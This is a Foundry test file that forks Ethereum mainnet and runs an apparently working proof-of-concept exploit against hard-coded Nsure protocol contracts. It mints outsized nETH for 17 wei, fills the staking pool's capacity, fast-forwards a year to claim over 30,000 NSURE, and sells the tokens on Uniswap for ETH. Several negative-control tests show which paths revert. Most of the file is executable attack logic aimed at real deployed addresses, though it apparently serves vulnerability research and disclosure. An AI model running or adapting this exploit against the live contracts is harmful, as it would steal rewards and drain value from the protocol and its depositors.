// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import {Test} from "forge-std/Test.sol";
import {console} from "forge-std/console.sol";
import {IERC20} from "forge-std/interfaces/IERC20.sol";

interface ICapitalConverter is IERC20 {
    function convert(uint256 amount) external payable;
    function exit(uint256 value) external;
    function smartBalance() external view returns (uint256);
    function maxConvert() external view returns (uint256);
    function paused() external view returns (bool);
    function owner() external view returns (address);
    function operator() external view returns (address);
    function setOperator(address) external;
    function setMaxConvert(uint256) external;
    function depositAt(address) external view returns (uint256);
}
interface ICapitalStake {
    function deposit(uint256 pid, uint256 amount) external;
    function claim(uint256 pid) external;
    function pendingNsure(uint256 pid, address user) external view returns (uint256);
    function userInfo(uint256 pid, address user) external view returns (uint256,uint256,uint256,uint256,uint256);
    function poolInfo(uint256 pid) external view returns (uint256,address,uint256,uint256,uint256,uint256);
    function capacityMax(uint256 pid) external view returns (uint256);
    function userCapacityMax(uint256 pid) external view returns (uint256);
    function nsurePerBlock() external view returns (uint256);
    function totalAllocPoint() external view returns (uint256);
    function paused() external view returns (bool);
    function canDeposit() external view returns (bool);
    function owner() external view returns (address);
    function signer() external view returns (address);
    function setSigner(address) external;
    function updateBlockReward(uint256) external;
    function setCapacityMax(uint256,uint256) external;
    function switchDeposit() external;
}
interface IUniV2Router {
    function swapExactTokensForETH(uint amountIn, uint amountOutMin, address[] calldata path, address to, uint deadline) external returns (uint[] memory amounts);
}
interface IPair {
    function getReserves() external view returns (uint112,uint112,uint32);
    function token0() external view returns (address);
}

contract NsureLiveTest is Test {
    address constant NSURE = 0x20945cA1df56D237fD40036d47E866C7DcCD2114;
    address constant CONVERTER = 0xa6b658Ce4b1CDb4E7d8f97dFFB549B8688CAFb84;
    address constant CS = 0xB98eD9800fCD2982d26Cf0E4a6B53C96bbeff6A6;
    address constant PAIR = 0xed196f5f01e8c99eF4c6d77B83CCaF629032A8f2;
    address constant ROUTER = 0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D;
    address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
    uint256 constant PIN = 26682521;
    uint256 constant YEAR_BLOCKS = 2_628_000;
    address attacker = address(0xA11CE);
    address attacker2 = address(0xB0B);

    function setUp() public {
        vm.createSelectFork(vm.envString("ETH_RPC"), PIN);
        vm.deal(attacker, 1 ether);
        vm.deal(attacker2, 1 ether);
    }

    function test_pinned_state() public {
        console.log("block", block.number);
        console.log("converter totalSupply", ICapitalConverter(CONVERTER).totalSupply());
        console.log("converter smartBalance", ICapitalConverter(CONVERTER).smartBalance());
        console.log("converter paused", ICapitalConverter(CONVERTER).paused());
        (uint256 amt,address lp,uint256 alloc,uint256 last,uint256 acc,uint256 pending) = ICapitalStake(CS).poolInfo(0);
        console.log("pool amount", amt);
        console.log("pool lastRewardBlock", last);
        console.log("pool accNsurePerShare", acc);
        console.log("pool pending", pending);
        console.log("capacityMax", ICapitalStake(CS).capacityMax(0));
        console.log("userCapacityMax", ICapitalStake(CS).userCapacityMax(0));
        console.log("nsurePerBlock", ICapitalStake(CS).nsurePerBlock());
        console.log("nsure totalSupply", IERC20(NSURE).totalSupply());
        console.log("CS nsure balance", IERC20(NSURE).balanceOf(CS));
        console.log("CS neth balance", IERC20(CONVERTER).balanceOf(CS));
        (uint112 r0,uint112 r1,) = IPair(PAIR).getReserves();
        console.log("pair token0", IPair(PAIR).token0());
        console.log("pair reserve0 NSURE", uint256(r0));
        console.log("pair reserve1 WETH", uint256(r1));
    }

    function test_live_exploit_1yr_claim_and_sale() public {
        ICapitalConverter conv = ICapitalConverter(CONVERTER);
        ICapitalStake cs = ICapitalStake(CS);
        (uint256 pAmt,,,,,) = cs.poolInfo(0);
        uint256 remaining = cs.capacityMax(0) - pAmt;
        console.log("remaining capacity nETH", remaining);
        uint256 eth0 = attacker.balance;
        vm.startPrank(attacker);
        uint256 g0 = gasleft();
        conv.convert{value: 17}(17);
        uint256 g1 = gasleft();
        uint256 minted = IERC20(CONVERTER).balanceOf(attacker);
        console.log("minted nETH for 17 wei", minted, "gas_convert_approx", g0 - g1);
        require(minted >= remaining, "insufficient mint");
        uint256 ga0 = gasleft();
        IERC20(CONVERTER).approve(CS, remaining);
        uint256 ga1 = gasleft();
        uint256 gd0 = gasleft();
        cs.deposit(0, remaining);
        uint256 gd1 = gasleft();
        vm.stopPrank();
        (uint256 uAmt,,,,) = cs.userInfo(0, attacker);
        (uint256 pAmtAfter,,,,,) = cs.poolInfo(0);
        console.log("staked user.amount", uAmt, "capacity now full", pAmtAfter);
        console.log("gas_approve_approx", ga0 - ga1, "gas_deposit_approx", gd0 - gd1);
        assertEq(uAmt, remaining);
        assertEq(pAmtAfter, cs.capacityMax(0));

        // Negative control: same-block exit rejected
        vm.prank(attacker);
        vm.expectRevert();
        conv.exit(1);
        // Negative control: additional deposit exceeds total capacity
        vm.prank(attacker);
        vm.expectRevert();
        cs.deposit(0, 1);
        // Same-block claim yields 0
        uint256 ns0 = IERC20(NSURE).balanceOf(attacker);
        uint256 gc0 = gasleft();
        vm.prank(attacker);
        cs.claim(0);
        uint256 gc1 = gasleft();
        console.log("same-block claimed NSURE", IERC20(NSURE).balanceOf(attacker) - ns0, "gas_claim_approx", gc0 - gc1);
        assertEq(IERC20(NSURE).balanceOf(attacker), ns0);

        // Warp 1 year of blocks and claim
        vm.roll(block.number + YEAR_BLOCKS);
        uint256 gainedBefore = IERC20(NSURE).balanceOf(attacker);
        uint256 gcl0 = gasleft();
        vm.prank(attacker);
        cs.claim(0);
        uint256 gcl1 = gasleft();
        uint256 gained = IERC20(NSURE).balanceOf(attacker) - gainedBefore;
        console.log("1yr claimed NSURE", gained, "gas_claim_after_year_approx", gcl0 - gcl1);
        require(gained > 30_000e18, "less than 30k");

        // Sell NSURE via Uniswap V2 router for ETH at live reserves
        uint256 ethBeforeSwap = attacker.balance;
        vm.startPrank(attacker);
        IERC20(NSURE).approve(ROUTER, gained);
        address[] memory path = new address[](2);
        path[0] = NSURE; path[1] = WETH;
        uint256 gs0 = gasleft();
        uint256[] memory outs = IUniV2Router(ROUTER).swapExactTokensForETH(gained, 0, path, attacker, block.timestamp + 100);
        uint256 gs1 = gasleft();
        vm.stopPrank();
        console.log("WETH out from sale", outs[1], "ETH received", attacker.balance - ethBeforeSwap); console.log("gas_swap_approx", gs0 - gs1);
        console.log("attacker ETH net vs start", attacker.balance - eth0);
    }

    function test_negative_controls_16wei_and_admin() public {
        ICapitalConverter conv = ICapitalConverter(CONVERTER);
        ICapitalStake cs = ICapitalStake(CS);
        (uint256 pAmt,,,,,) = cs.poolInfo(0);
        uint256 remaining = cs.capacityMax(0) - pAmt;
        vm.startPrank(attacker2);
        conv.convert{value: 16}(16);
        uint256 minted = IERC20(CONVERTER).balanceOf(attacker2);
        console.log("16 wei minted nETH", minted, "remaining", remaining);
        require(minted < remaining, "16 wei unexpectedly enough");
        IERC20(CONVERTER).approve(CS, remaining);
        vm.expectRevert();
        cs.deposit(0, remaining);
        // admin/owner paths revert
        vm.expectRevert(); cs.updateBlockReward(1);
        vm.expectRevert(); cs.setSigner(attacker2);
        vm.expectRevert(); cs.setCapacityMax(0, type(uint256).max);
        vm.expectRevert(); cs.switchDeposit();
        vm.expectRevert(); conv.setOperator(attacker2);
        vm.expectRevert(); conv.setMaxConvert(type(uint256).max);
        vm.stopPrank();
    }

    function test_negative_control_roundtrip_no_profit() public {
        ICapitalConverter conv = ICapitalConverter(CONVERTER);
        uint256 start = attacker2.balance;
        vm.prank(attacker2);
        conv.convert{value: 1000}(1000);
        uint256 minted = IERC20(CONVERTER).balanceOf(attacker2);
        vm.roll(block.number + 1);
        vm.prank(attacker2);
        conv.exit(minted);
        uint256 end = attacker2.balance;
        console.log("roundtrip 1000 wei minted", minted); console.log("ETH delta vs start", int256(end) - int256(start));
        require(end <= start, "roundtrip profited in ETH");
    }
}
